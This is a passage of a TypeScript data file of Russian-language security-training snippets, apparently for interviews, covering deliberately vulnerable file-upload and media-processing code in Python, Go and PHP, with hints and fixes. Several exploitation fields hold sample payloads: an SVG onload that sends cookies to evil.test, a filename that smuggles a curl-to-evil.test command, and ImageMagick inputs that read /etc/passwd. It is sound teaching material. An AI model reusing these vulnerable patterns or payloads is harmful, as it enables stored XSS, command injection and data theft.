import type { Snippet } from '../types/domain'

export const FILE_UPLOAD_MEDIA_SNIPPETS: Snippet[] = [
  {
    id: 'python-upload-content-type-only-01',
    title: 'Python (FastAPI): Валидация загружаемого файла только по заголовку Content-Type',
    language: 'python',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['python', 'fastapi', 'file-upload', 'magic-bytes', 'content-type'],
    isVulnerable: true,
    vulnerableLines: [10, 14],
    code: `from pathlib import Path
import uuid
from fastapi import FastAPI, HTTPException, UploadFile

app = FastAPI()
ALLOWED_MIME_TYPES = {"image/jpeg", "image/png", "image/webp"}

@app.post("/api/v1/avatars")
async def upload_avatar(file: UploadFile):
    if file.content_type not in ALLOWED_MIME_TYPES:
        raise HTTPException(status_code=400, detail="Unsupported media type")

    target = Path("/var/www/uploads") / f"{uuid.uuid4()}.bin"
    target.write_bytes(await file.read())
    return {"path": str(target)}`,
    hints: [
      'Откуда FastAPI берёт значение file.content_type?',
      'Заголовок Content-Type в multipart-запросе полностью контролируется клиентом.',
      'Также await file.read() без лимита размера загружает файл целиком в RAM (DoS).',
    ],
    explanation: {
      rootCause:
        'Проверка типа файла опирается исключительно на клиентский заголовок Content-Type, не анализируя реальное содержимое файла (magic bytes) и не перекодируя изображение. Также отсутствует ограничение размера файла.',
      exploitation:
        'Атакующий отправляет HTML/JS или исполняемый файл с поддельным заголовком Content-Type: image/png и обходит фильтр формата.',
      fixCode: `from PIL import Image
import io

# 1. Ограничить размер читаемых данных.
# 2. Проверить реальный формат по содержимому (Pillow Image.open().verify() или python-magic)
#    и пересохранить изображение (re-encode), очистив EXIF и потенциальный полиглот-хвост.`,
      fixNotes:
        'Проверяйте сигнатуру файла (magic bytes / libmagic) и перекодируйте изображения через Pillow/libvips, чтобы отбросить полиглоты и вредоносные метаданные.',
      interviewChecklist: [
        'Понимать, что file.content_type контролируется клиентом',
        'Указать на необходимость проверки magic bytes и перекодирования изображения',
        'Отметить отсутствие лимита размера перед await file.read()',
      ],
    },
  },
  {
    id: 'go-upload-multipart-header-02',
    title: 'Go (net/http): Доверие к Content-Type multipart-заголовка без http.DetectContentType',
    language: 'go',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['go', 'file-upload', 'content-type', 'magic-bytes'],
    isVulnerable: true,
    vulnerableLines: [18, 19, 24],
    code: `package media

import (
	"io"
	"net/http"
	"os"
	"path/filepath"
)

func UploadReceiptHandler(w http.ResponseWriter, r *http.Request) {
	file, header, err := r.FormFile("receipt")
	if err != nil {
		http.Error(w, "invalid upload", http.StatusBadRequest)
		return
	}
	defer file.Close()

	contentType := header.Header.Get("Content-Type")
	if contentType != "application/pdf" && contentType != "image/png" {
		http.Error(w, "invalid file type", http.StatusUnsupportedMediaType)
		return
	}

	dstPath := filepath.Join("/srv/storage/receipts", filepath.Base(header.Filename))
	dst, err := os.Create(dstPath)
	if err != nil {
		http.Error(w, "storage error", http.StatusInternalServerError)
		return
	}
	defer dst.Close()

	_, _ = io.Copy(dst, file)
	w.WriteHeader(http.StatusCreated)
}`,
    hints: [
      'Можно ли доверять header.Header.Get("Content-Type") и оригинальному header.Filename?',
      'В Go первые 512 байт файла нужно проверять через http.DetectContentType.',
      'Сохранение под оригинальным именем filepath.Base(header.Filename) также позволяет перезаписать существующие файлы и подложить произвольное расширение (например, .html).',
    ],
    explanation: {
      rootCause:
        'Проверяется только клиентский заголовок Content-Type части multipart, а файл сохраняется с оригинальным именем клиента без анализа первых байт (http.DetectContentType / image.DecodeConfig) и без ограничения размера (MaxBytesReader).',
      exploitation:
        'Атакующий загружает файл evil.html с Content-Type: image/png — файл сохраняется как evil.html и может быть отдан браузеру как HTML (Stored XSS) или перезаписать чужой чек с тем же именем.',
      fixCode: `// 1. Ограничить размер тела через http.MaxBytesReader.
// 2. Прочитать первые 512 байт и проверить через http.DetectContentType(buf) + image.DecodeConfig / PDF-парсер.
// 3. Генерировать случайное имя файла (UUID) с расширением, вычисленным на сервере по проверенному MIME.`,
      fixNotes:
        'Всегда проверяйте реальные magic bytes (http.DetectContentType + декодер формата), генерируйте безопасное случайное имя на сервере и ограничивайте размер загрузки.',
      interviewChecklist: [
        'Указать на подделку header.Header.Get("Content-Type")',
        'Показать риск сохранения с оригинальным header.Filename (перезапись и подмена расширения)',
        'Предложить http.MaxBytesReader + http.DetectContentType + UUID-имя',
      ],
    },
  },
  {
    id: 'php-upload-files-type-only-03',
    title: 'PHP: Проверка $_FILES["type"] без анализа содержимого через finfo',
    language: 'php',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['php', 'file-upload', 'content-type', 'magic-bytes'],
    isVulnerable: true,
    vulnerableLines: [11],
    code: `<?php

function saveInvoiceAttachment(array $uploadedFile, string $storageDir): string
{
    $allowedTypes = ['application/pdf', 'image/jpeg', 'image/png'];

    if ($uploadedFile['error'] !== UPLOAD_ERR_OK) {
        throw new RuntimeException('Upload failed');
    }

    if (!in_array($uploadedFile['type'], $allowedTypes, true)) {
        throw new InvalidArgumentException('Invalid MIME type');
    }

    $targetPath = $storageDir . '/' . bin2hex(random_bytes(16)) . '.dat';
    move_uploaded_file($uploadedFile['tmp_name'], $targetPath);
    return $targetPath;
}`,
    hints: [
      'Откуда PHP заполняет ключ $uploadedFile["type"] в массиве $_FILES?',
      '$_FILES["type"] берётся напрямую из HTTP-заголовка Content-Type, присланного браузером/клиентом.',
      'В PHP для проверки реального MIME-типа файла нужно использовать finfo(FILEINFO_MIME_TYPE).',
    ],
    explanation: {
      rootCause:
        'Функция проверяет $uploadedFile["type"] из $_FILES, которое полностью подделывается клиентом в multipart-запросе, вместо анализа временного файла на диске.',
      exploitation:
        'Злоумышленник загружает произвольный файл (например, PHP-скрипт, HTML или полиглот), указав Content-Type: application/pdf, и успешно сохраняет его в хранилище.',
      fixCode: `$finfo = new finfo(FILEINFO_MIME_TYPE);
$realMime = $finfo->file($uploadedFile['tmp_name']);
if (!in_array($realMime, $allowedTypes, true)) {
    throw new InvalidArgumentException('Invalid file signature');
}`,
      fixNotes:
        'Для проверки содержимого в PHP используйте finfo(FILEINFO_MIME_TYPE) (или getimagesize / перекодирование через GD/Imagick для изображений).',
      interviewChecklist: [
        'Знать, что $_FILES["type"] не проверяет содержимое файла',
        'Предложить finfo(FILEINFO_MIME_TYPE) и перекодирование изображений',
      ],
    },
  },
  {
    id: 'python-flask-upload-extension-only-04',
    title: 'Python (Flask): Валидация изображения только по расширению файла',
    language: 'python',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['python', 'flask', 'file-upload', 'extension-only'],
    isVulnerable: true,
    vulnerableLines: [12, 14],
    code: `import os
from flask import Flask, jsonify, request
from werkzeug.utils import secure_filename

app = Flask(__name__)
ALLOWED_EXTENSIONS = {".png", ".jpg", ".jpeg", ".gif"}

@app.post("/upload/banner")
def upload_banner():
    banner = request.files["banner"]
    filename = secure_filename(banner.filename or "")
    ext = os.path.splitext(filename)[1].lower()

    if ext not in ALLOWED_EXTENSIONS:
        return jsonify({"error": "Invalid extension"}), 400

    save_path = os.path.join("/opt/app/static/banners", filename)
    banner.save(save_path)
    return jsonify({"url": f"/static/banners/{filename}"})`,
    hints: [
      'Гарантирует ли secure_filename + проверка расширения .png/.jpg, что внутри файла действительно картинка?',
      'Можно загрузить HTML/JS-код или исполняемый файл, просто назвав его banner.png.',
      'Также сохранение под именем filename позволяет перезаписать существующий баннер.',
    ],
    explanation: {
      rootCause:
        'Проверка ограничивается расширением файла (ext in ALLOWED_EXTENSIONS), не проверяя содержимое (magic bytes) и не перекодируя изображение. Кроме того, имя файла не рандомизируется.',
      exploitation:
        'Атакующий загружает произвольный контент (например, HTML-полиглот или вредоносный payload) с расширением .png, перезаписывает чужой статический файл с тем же именем или использует его при наличии MIME-sniffing (без X-Content-Type-Options: nosniff).',
      fixCode: `# 1. Проверить содержимое через Pillow (Image.open -> verify -> save в новый буфер).
# 2. Генерировать новое UUID-имя с расширением по реальному формату.
# 3. На статике отдавать заголовок X-Content-Type-Options: nosniff.`,
      fixNotes:
        'secure_filename защищает только от Path Traversal в имени файла, но не проверяет содержимое и не предотвращает коллизию имён.',
      interviewChecklist: [
        'Понимать, что secure_filename защищает от Path Traversal, но не от подмены контента',
        'Указать на необходимость magic bytes / перекодирования (Pillow) и UUID-имён',
        'Отметить важность X-Content-Type-Options: nosniff',
      ],
    },
  },
  {
    id: 'go-upload-svg-inline-xss-05',
    title: 'Go (net/http): Загрузка SVG и прямая отдача с Content-Type: image/svg+xml inline',
    language: 'go',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['go', 'svg', 'xss', 'stored-xss', 'file-upload'],
    isVulnerable: true,
    vulnerableLines: [19, 32, 33],
    code: `package handlers

import (
	"io"
	"net/http"
	"os"
	"path/filepath"
)

func ServeAndUploadLogo(w http.ResponseWriter, r *http.Request) {
	if r.Method == http.MethodPost {
		file, header, err := r.FormFile("logo")
		if err != nil {
			http.Error(w, "bad request", http.StatusBadRequest)
			return
		}
		defer file.Close()

		ext := filepath.Ext(header.Filename)
		if ext != ".png" && ext != ".svg" {
			http.Error(w, "only png and svg allowed", http.StatusBadRequest)
			return
		}

		out, _ := os.Create(filepath.Join("/data/logos", filepath.Base(header.Filename)))
		defer out.Close()
		_, _ = io.Copy(out, file)
		w.WriteHeader(http.StatusOK)
		return
	}

	name := filepath.Base(r.URL.Query().Get("name"))
	w.Header().Set("Content-Type", "image/svg+xml")
	w.Header().Set("Content-Disposition", "inline")
	http.ServeFile(w, r, filepath.Join("/data/logos", name))
}`,
    hints: [
      'Что может содержаться внутри SVG-файла?',
      'SVG — это XML-документ, поддерживающий теги <script>, onload="..." и <foreignObject>.',
      'При прямой отдаче с image/svg+xml и Content-Disposition: inline на основном домене браузер выполнит JS в контексте origin!',
    ],
    explanation: {
      rootCause:
        'Приложение принимает произвольные SVG-файлы без санитизации XML и отдаёт их с основного домена с Content-Type: image/svg+xml и Content-Disposition: inline (более того, ставит image/svg+xml даже для .png).',
      exploitation:
        'Атакующий загружает SVG с `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(\'https://evil.test/?c=\'+document.cookie)">`. Когда жертва открывает ссылку на логотип, скрипт выполняется в origin приложения (Stored XSS).',
      fixCode: `// 1. Не принимайте SVG от пользователей (конвертируйте в PNG/WebP) или строго санитизируйте XML.
// 2. Отдавайте пользовательский контент с отдельного изолированного домена (sandbox origin)
//    или с Content-Disposition: attachment + Content-Security-Policy: sandbox.`,
      fixNotes:
        'Пользовательские SVG без жёсткой санитизации и изоляции домена — классический вектор Stored XSS.',
      interviewChecklist: [
        'Распознать Stored XSS через SVG (<script>, onload)',
        'Предложить санитизацию/конвертацию в растр или вынос на отдельный sandbox-домен',
        'Упомянуть Content-Disposition: attachment и CSP: default-src none / sandbox',
      ],
    },
  },
  {
    id: 'python-fastapi-svg-naive-check-06',
    title: 'Python (FastAPI): Наивная проверка `<svg` и отдача без санитизации (Stored XSS)',
    language: 'python',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['python', 'fastapi', 'svg', 'xss', 'xxe'],
    isVulnerable: true,
    vulnerableLines: [12, 23],
    code: `from pathlib import Path
from fastapi import FastAPI, HTTPException, UploadFile
from fastapi.responses import FileResponse

app = FastAPI()
UPLOAD_ROOT = Path("/srv/media/icons")

@app.post("/icons")
async def upload_icon(file: UploadFile):
    data = await file.read()
    is_png = data.startswith(b"\\x89PNG\\r\\n\\x1a\\n")
    is_svg = b"<svg" in data[:256].lower()

    if not (is_png or is_svg):
        raise HTTPException(status_code=400, detail="Unsupported image format")

    safe_name = Path(file.filename or "icon.svg").name
    (UPLOAD_ROOT / safe_name).write_bytes(data)
    return {"icon": safe_name}

@app.get("/icons/{icon_name}")
def get_icon(icon_name: str):
    return FileResponse(UPLOAD_ROOT / Path(icon_name).name)`,
    hints: [
      'Что позволяет загрузить проверка b"<svg" in data[:256].lower()?',
      'Можно загрузить файл evil.html с текстом `<!-- <svg --> <script>alert(1)</script>`, и FileResponse отдаст его как text/html!',
      'Даже валидный .svg без очистки XML содержит <script> / onload и даёт Stored XSS.',
    ],
    explanation: {
      rootCause:
        'Проверка `b"<svg" in data[:256].lower()` пропускает произвольные HTML-файлы, а сам SVG не очищается от активных элементов (<script>, обработчиков событий) и отдаётся с основного домена через FileResponse.',
      exploitation:
        'Злоумышленник загружает `xss.html` с `<!-- <svg --> <script>...</script>`, и `GET /icons/xss.html` отдаёт полноценный text/html с выполнением скрипта в браузере жертвы (Stored XSS).',
      fixCode: `# 1. Запретить произвольные HTML/SVG или санитизировать SVG XML-парсером (defusedxml + белый список тегов/атрибутов).
# 2. Отдавать пользовательские файлы только с отдельного домена без доступа к cookies
#    и с заголовками X-Content-Type-Options: nosniff и Content-Security-Policy: sandbox.`,
      fixNotes:
        'Никогда не проверяйте формат через поиск подстроки (<svg) и не отдавайте пользовательские .html/.svg с основного домена.',
      interviewChecklist: [
        'Показать обход проверки подстроки <svg через .html файл',
        'Отметить Stored XSS в несанитизированном SVG на основном домене',
        'Предложить отдельный sandbox-домен + CSP + X-Content-Type-Options: nosniff',
      ],
    },
  },
  {
    id: 'php-upload-svg-finfo-xss-07',
    title: 'PHP: Приём SVG после finfo_file в публичную папку без санитизации',
    language: 'php',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['php', 'svg', 'xss', 'file-upload'],
    isVulnerable: true,
    vulnerableLines: [6, 12, 14],
    code: `<?php

$finfo = new finfo(FILEINFO_MIME_TYPE);
$mime = $finfo->file($_FILES['badge']['tmp_name']);

$allowedMimes = ['image/png', 'image/jpeg', 'image/svg+xml'];
if (!in_array($mime, $allowedMimes, true)) {
    http_response_code(415);
    exit('Unsupported format');
}

$ext = $mime === 'image/svg+xml' ? 'svg' : 'png';
$publicName = uniqid('badge_', true) . '.' . $ext;
move_uploaded_file($_FILES['badge']['tmp_name'], __DIR__ . '/public/badges/' . $publicName);

header('Content-Type: application/json');
echo json_encode(['badge_url' => '/badges/' . $publicName]);`,
    hints: [
      'finfo_file корректно определил, что файл является image/svg+xml, но безопасно ли его сразу класть в /public/badges/?',
      'Веб-сервер (Nginx/Apache) отдаст .svg с Content-Type: image/svg+xml с того же домена.',
      'Внутри SVG может быть встроен JavaScript (Stored XSS).',
    ],
    explanation: {
      rootCause:
        'Хотя finfo_file проверяет реальный MIME-тип, в списке $allowedMimes разрешён image/svg+xml, который сохраняется прямо в публичную директорию веб-сервера без XML-санитизации и без изоляции домена.',
      exploitation:
        'При открытии URL `/badges/badge_...svg` браузер исполняет `<script>` или `onload` внутри SVG в контексте основного сайта (кража сессии/CSRF-действия).',
      fixCode: `// Исключите image/svg+xml из публично отдаваемых форматов (разрешите только png/jpeg/webp),
// либо санитизируйте SVG (enshrined/svg-sanitize) и отдавайте со статического sandbox-домена.`,
      fixNotes:
        'Проверка magic bytes через finfo_file не защищает от Stored XSS в SVG — активные форматы (SVG, HTML) требуют санитизации или выноса на отдельный домен.',
      interviewChecklist: [
        'Понимать, что finfo_file не проверяет отсутствие <script> внутри SVG',
        'Предложить убрать SVG (растеризовать) или санитизировать + отдавать с отдельного домена',
      ],
    },
  },
  {
    id: 'go-upload-svg-fileserver-08',
    title: 'Go (http.FileServer): Сохранение SVG в ./public без заголовков изоляции',
    language: 'go',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['go', 'svg', 'xss', 'file-upload', 'fileserver'],
    isVulnerable: true,
    vulnerableLines: [12, 22, 27],
    code: `package main

import (
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strings"
)

func main() {
	http.Handle("/assets/", http.StripPrefix("/assets/", http.FileServer(http.Dir("./public"))))

	http.HandleFunc("/api/theme/icon", func(w http.ResponseWriter, r *http.Request) {
		f, hdr, err := r.FormFile("file")
		if err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		defer f.Close()

		if !strings.HasSuffix(strings.ToLower(hdr.Filename), ".svg") {
			http.Error(w, "svg required", http.StatusBadRequest)
			return
		}

		dst, _ := os.Create(filepath.Join("./public", filepath.Base(hdr.Filename)))
		defer dst.Close()
		_, _ = io.Copy(dst, f)
	})

	_ = http.ListenAndServe(":8080", nil)
}`,
    hints: [
      'Что происходит, когда файл .svg попадает в ./public, раздаваемую через http.FileServer?',
      'http.FileServer по расширению .svg выставит Content-Type: image/svg+xml без CSP и без Content-Disposition: attachment.',
      'Кроме того, проверяется только суффикс имени файла, а оригинальное имя позволяет перезаписать файлы в ./public.',
    ],
    explanation: {
      rootCause:
        'Файлы с расширением .svg принимаются без проверки и санитизации, сохраняются с оригинальным именем в публичную директорию ./public и отдаются через http.FileServer с основного origin без изоляционных заголовков.',
      exploitation:
        'Атакующий загружает вредоносный SVG (или перезаписывает существующую иконку темы в ./public), и при открытии `/assets/evil.svg` в браузере срабатывает Stored XSS на основном домене.',
      fixCode: `// 1. Очищать SVG от скриптов/обработчиков и переименовывать файл в UUID.
// 2. Обернуть http.FileServer middleware, добавляющим для пользовательских загрузок:
//    Content-Security-Policy: default-src 'none'; sandbox
//    X-Content-Type-Options: nosniff
//    Content-Disposition: attachment (или раздавать с отдельного домена).`,
      fixNotes:
        'Любая директория с пользовательскими загрузками, раздаваемая http.FileServer, должна быть защищена заголовками CSP sandbox / nosniff или вынесена на отдельный домен.',
      interviewChecklist: [
        'Указать на Stored XSS при отдаче .svg через http.FileServer с основного домена',
        'Отметить перезапись файлов из-за filepath.Base(hdr.Filename)',
        'Предложить CSP sandbox, X-Content-Type-Options: nosniff или отдельный домен',
      ],
    },
  },
  {
    id: 'python-imagemagick-shell-true-09',
    title: 'Python (ImageMagick): Вызов convert через shell=True с именем загруженного файла',
    language: 'python',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['python', 'imagemagick', 'command-injection', 'shell-true'],
    isVulnerable: true,
    vulnerableLines: [9, 10],
    code: `import subprocess
from pathlib import Path

def generate_thumbnail(upload_dir: str, original_filename: str) -> str:
    safe_name = Path(original_filename).name
    src_path = f"{upload_dir}/{safe_name}"
    dst_path = f"{upload_dir}/thumb_{safe_name}"

    cmd = f"convert {src_path} -resize 256x256 {dst_path}"
    subprocess.run(cmd, shell=True, check=True)
    return dst_path`,
    hints: [
      'Защищает ли Path(original_filename).name от символов ;, |, $(), ` в имени файла?',
      'Нет! Эти символы допустимы в именах файлов в Linux/macOS.',
      'При передаче cmd в subprocess.run(..., shell=True) возникает OS Command Injection.',
    ],
    explanation: {
      rootCause:
        'Имя файла из original_filename (после .name всё ещё содержащее произвольные символы оболочки) интерполируется в командную строку для subprocess.run(..., shell=True).',
      exploitation:
        'Загрузка файла с именем `img.png;id>.txt` приводит к выполнению произвольной команды на сервере (OS Command Injection). Даже без shell=True ImageMagick имеет риски делегатов и подмены кодера.',
      fixCode: `# Не вызывайте shell=True и по возможности используйте библиотеку Pillow вместо ImageMagick CLI.
# Если нужен CLI: передавайте список аргументов, генерируйте UUID-имена на диске
# и явно фиксируйте префикс формата (например, f"png:{src_uuid}").`,
      fixNotes:
        'Убирайте shell=True, никогда не подставляйте пользовательские имена файлов в команды и используйте безопасные библиотеки обработки (Pillow/libvips) с жёсткой политикой ImageMagick policy.xml.',
      interviewChecklist: [
        'Понимать, что Path.name не удаляет shell-метасимволы (;, $, |)',
        'Найти OS Command Injection в subprocess.run(cmd, shell=True)',
        'Предложить UUID-имена + отказ от shell=True (или переход на Pillow)',
      ],
    },
  },
  {
    id: 'php-ffmpeg-shell-exec-10',
    title: 'PHP (FFmpeg): Конкатенация имени видеофайла в вызов shell_exec',
    language: 'php',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['php', 'ffmpeg', 'command-injection', 'shell_exec'],
    isVulnerable: true,
    vulnerableLines: [11, 12],
    code: `<?php

function extractVideoPreview(array $videoUpload, string $workDir): string
{
    $originalName = basename($videoUpload['name']);
    $inputPath = $workDir . '/' . $originalName;
    $outputPath = $workDir . '/preview_' . pathinfo($originalName, PATHINFO_FILENAME) . '.jpg';

    move_uploaded_file($videoUpload['tmp_name'], $inputPath);

    $command = "ffmpeg -y -i " . $inputPath . " -ss 00:00:01 -vframes 1 " . $outputPath;
    shell_exec($command);

    return $outputPath;
}`,
    hints: [
      'Удаляет ли basename() символы командной строки вроде ;, &&, $(...)?',
      'Нет, basename() убирает только разделители директорий.',
      'Передача $inputPath в shell_exec($command) без экранирования даёт OS Command Injection.',
    ],
    explanation: {
      rootCause:
        'Имя файла из $videoUpload["name"] после basename() подставляется напрямую в строку команды shell_exec() без escapeshellarg() и без замены на случайное имя.',
      exploitation:
        'Передав имя файла `video;curl https://evil.test/?k=$(id);.mp4`, атакующий получает удалённое выполнение команд (RCE) на сервере транскодирования.',
      fixCode: `$safeId = bin2hex(random_bytes(16));
$inputPath = $workDir . '/' . $safeId . '.bin';
$outputPath = $workDir . '/preview_' . $safeId . '.jpg';
move_uploaded_file($videoUpload['tmp_name'], $inputPath);

$cmd = 'ffmpeg -y -i ' . escapeshellarg($inputPath) . ' -ss 00:00:01 -vframes 1 ' . escapeshellarg($outputPath);
shell_exec($cmd);`,
      fixNotes:
        'Генерируйте случайные имена файлов на сервере вместо пользовательского name, всегда используйте escapeshellarg() (или proc_open с массивом аргументов) и ограничивайте протоколы FFmpeg (-protocol_whitelist file).',
      interviewChecklist: [
        'Найти OS Command Injection в shell_exec($command)',
        'Отметить недостаточность basename() для защиты от shell-инъекций',
        'Предложить UUID-имена, escapeshellarg() и -protocol_whitelist в FFmpeg',
      ],
    },
  },
  {
    id: 'go-ffmpeg-argument-protocol-injection-11',
    title: 'Go (FFmpeg): Передача пользовательского имени в exec.Command без защиты от флагов и протоколов',
    language: 'go',
    category: 'file-upload-media',
    difficulty: 'middle',
    tags: ['go', 'ffmpeg', 'argument-injection', 'ssrf'],
    isVulnerable: true,
    vulnerableLines: [12, 14, 18],
    code: `package transcoder

import (
	"os/exec"
	"path/filepath"
)

func ConvertAudioToMp3(baseDir string, userFilename string) (string, error) {
	cleanName := filepath.Base(userFilename)
	outName := cleanName + ".mp3"

	cmd := exec.Command(
		"ffmpeg",
		"-i", cleanName,
		"-vn",
		"-ar", "44100",
		"-ac", "2",
		outName,
	)
	cmd.Dir = baseDir
	err := cmd.Run()
	return filepath.Join(baseDir, outName), err
}`,
    hints: [
      'exec.Command не запускает shell, но какие риски остаются при передаче cleanName и outName в FFmpeg?',
      '1) Если outName начинается с дефиса (-), FFmpeg воспримет его как флаг! 2) Внутри входного файла (HLS/m3u8/concat) или имени FFmpeg поддерживает сетевые протоколы (http://, concat:, subfile:).',
      'Используйте случайное имя файла без дефиса в начале и флаг -protocol_whitelist file.',
    ],
    explanation: {
      rootCause:
        'Несмотря на отсутствие shell, пользовательское имя cleanName передаётся в FFmpeg без гарантированного безопасного имени (риск Argument Injection через ведущий дефис в outName) и без ограничения протоколов (-protocol_whitelist).',
      exploitation:
        'Имя файла вида `-filter_complex ...` или вредоносный медиафайл (например, HLS-плейлист, замаскированный под аудио) заставляет FFmpeg выполнять сетевые запросы (SSRF) или читать локальные файлы через concat/subfile.',
      fixCode: `// 1. Генерируйте безопасные UUID-имена без ведущих дефисов (или передавайте "./" + name).
// 2. Ограничивайте входной демуксер и протоколы:
//    exec.Command("ffmpeg", "-protocol_whitelist", "file", "-i", safeInput, ..., safeOutput)`,
      fixNotes:
        'При работе с FFmpeg используйте сгенерированные UUID-имена, -protocol_whitelist file (запрещающий http/https/concat/tcp) и запускайте транскодер в изолированном контейнере без сети.',
      interviewChecklist: [
        'Понимать разницу между Command Injection и Argument Injection (ведущий "-")',
        'Знать про SSRF / LFI в FFmpeg (HLS/m3u8, concat) и защиту через -protocol_whitelist file',
        'Рекомендовать UUID-имена файлов вместо userFilename',
      ],
    },
  },
  {
    id: 'python-imagemagick-coder-prefix-12',
    title: 'Python (ImageMagick): Вызов magick без фиксации кодера и защиты от флагов',
    language: 'python',
    category: 'file-upload-media',
    difficulty: 'middle',
    tags: ['python', 'imagemagick', 'argument-injection', 'coder-injection'],
    isVulnerable: true,
    vulnerableLines: [9, 10],
    code: `import subprocess
from pathlib import Path

def normalize_image(storage_dir: str, uploaded_name: str, output_name: str):
    clean_input = Path(uploaded_name).name
    clean_output = Path(output_name).name

    subprocess.run(
        ["magick", clean_input, "-strip", "-quality", "85", clean_output],
        cwd=storage_dir,
        check=True,
    )`,
    hints: [
      'Что означает синтаксис `ephemeral:/tmp/x` или `msl:/etc/passwd` или `caption:@/etc/passwd` в ImageMagick?',
      'ImageMagick интерпретирует префиксы с двоеточием (`coder:path`) и файлы начинающиеся с `@` или `-`!',
      'Даже в списке аргументов subprocess.run без shell=True атакующий может подменить кодер или передать флаг.',
    ],
    explanation: {
      rootCause:
        'Недоверенные имена clean_input и clean_output передаются в CLI `magick` без замены на UUID-имена и без явного префикса кодера (например, `png:input.bin`).',
      exploitation:
        'Передача имени вида `text:@/etc/passwd`, `ephemeral:...` или начинающегося с `-` позволяет читать локальные файлы, удалять файлы или подменять опции ImageMagick (Argument / Coder Injection).',
      fixCode: `# 1. Используйте внутренние UUID-имена (например, input.bin, output.jpg) и явный префикс формата:
#    subprocess.run(["magick", f"png:{safe_in}", "-strip", "-quality", "85", f"jpg:{safe_out}"], ...)
# 2. Предпочтительно заменить CLI ImageMagick на Pillow/libvips и настроить строгий policy.xml.`,
      fixNotes:
        'Фиксируйте кодер ImageMagick явным префиксом (`png:`, `jpg:`), не передавайте имена от пользователя и отключайте опасные кодеры (MSL, MVG, SVG, PDF, HTTPS) в `policy.xml`.',
      interviewChecklist: [
        'Знать об особенностях парсинга аргументов в ImageMagick (`coder:file`, `@file`, ведущий `-`)',
        'Предложить UUID-имена + явный префикс формата (`png:...`)',
        'Упомянуть настройку ImageMagick `policy.xml`',
      ],
    },
  },
  {
    id: 'python-zip-extractall-bomb-13',
    title: 'Python (FastAPI / zipfile): Распаковка через extractall() без лимита на размер (Zip Bomb)',
    language: 'python',
    category: 'file-upload-media',
    difficulty: 'junior',
    tags: ['python', 'fastapi', 'zip-bomb', 'dos', 'zipfile'],
    isVulnerable: true,
    vulnerableLines: [14],
    code: `import io
import zipfile
from fastapi import FastAPI, HTTPException, UploadFile

app = FastAPI()

@app.post("/api/v1/import-archive")
async def import_archive(archive: UploadFile):
    raw = await archive.read()
    if len(raw) > 5 * 1024 * 1024:
        raise HTTPException(status_code=413, detail="Archive too large")

    with zipfile.ZipFile(io.BytesIO(raw)) as zf:
        zf.extractall("/tmp/imported_bundle")

    return {"status": "extracted"}`,
    hints: [
      'Размер сжатого архива ограничен 5 МБ. А сколько данных может оказаться после распаковки?',
      'Zip Bomb (например, 42.zip) размером 5 МБ может распаковаться в десятки гигабайт и заполнить диск (DoS).',
      'Также не ограничивается количество файлов (inodes exhaustion) и не проверяется степень сжатия.',
    ],
    explanation: {
      rootCause:
        'Проверяется только размер сжатого файла (5 МБ), после чего вызывается zf.extractall() без контроля суммарного объёма фактически распакованных байт и количества записей.',
      exploitation:
        'Атакующий загружает 5-мегабайтный Zip Bomb, который при extractall() разворачивается в гигабайты нулей, исчерпывая диск (/tmp) и вызывая отказ в обслуживании (DoS).',
      fixCode: `# Итерируйтесь по zf.infolist(), ограничивая число файлов (MAX_FILES)
# и читая поток чанками с подсчётом фактически прочитанных байт (не доверяйте только info.file_size,
# его можно подделать в заголовке ZIP!):
# if total_uncompressed > MAX_UNCOMPRESSED_BYTES: raise HTTPException(413, ...)`,
      fixNotes:
        'Не полагайтесь только на `ZipInfo.file_size` (он может быть подделан в заголовке) — считайте реально прочитанные байты при потоковом чтении и ограничивайте число записей.',
      interviewChecklist: [
        'Распознать Zip Bomb при проверке только сжатого размера',
        'Указать, что нужно считать реальный поток байт при распаковке, а не только заголовок file_size',
        'Ограничить количество файлов в архиве и проверять пути (Zip Slip)',
      ],
    },
  },
  {
    id: 'go-zip-iocopy-no-limit-14',
    title: 'Go (archive/zip): Распаковка через io.Copy(out, rc) без io.LimitReader (Zip Bomb)',
    language: 'go',
    category: 'file-upload-media',
    difficulty: 'middle',
    tags: ['go', 'archive-zip', 'zip-bomb', 'dos'],
    isVulnerable: true,
    vulnerableLines: [36],
    code: `package archive

import (
	"archive/zip"
	"io"
	"os"
	"path/filepath"
	"strings"
)

func UnpackBundle(zipPath string, destDir string) error {
	reader, err := zip.OpenReader(zipPath)
	if err != nil {
		return err
	}
	defer reader.Close()

	cleanDest := filepath.Clean(destDir) + string(os.PathSeparator)

	for _, f := range reader.File {
		target := filepath.Join(destDir, f.Name)
		if !strings.HasPrefix(target, cleanDest) {
			continue
		}
		if f.FileInfo().IsDir() {
			_ = os.MkdirAll(target, 0o750)
			continue
		}
		_ = os.MkdirAll(filepath.Dir(target), 0o750)

		rc, err := f.Open()
		if err != nil {
			return err
		}
		out, err := os.Create(target)
		if err != nil {
			rc.Close()
			return err
		}
		_, err = io.Copy(out, rc)
		out.Close()
		rc.Close()
		if err != nil {
			return err
		}
	}
	return nil
}`,
    hints: [
      'Защита от Zip Slip (strings.HasPrefix) здесь есть, но что произойдёт при распаковке Zip Bomb?',
      'io.Copy(out, rc) копирует неограниченный поток байт из сжатой записи.',
      'Используйте io.LimitReader(rc, remainingQuota + 1) и ограничивайте len(reader.File).',
    ],
    explanation: {
      rootCause:
        'Хотя в функции есть проверка пути (anti-Zip-Slip), io.Copy(out, rc) распаковывает каждый файл без лимита на суммарный объём данных и количество записей в reader.File.',
      exploitation:
        'Вредоносный ZIP-архив с высоким коэффициентом сжатия (или тысячами мелких файлов) приведёт к исчерпанию места на диске или inode (DoS).',
      fixCode: `const maxTotalBytes int64 = 50 * 1024 * 1024
const maxFiles = 500
// Проверить len(reader.File) <= maxFiles
// При копировании использовать:
// n, err := io.CopyN(out, rc, remaining+1)
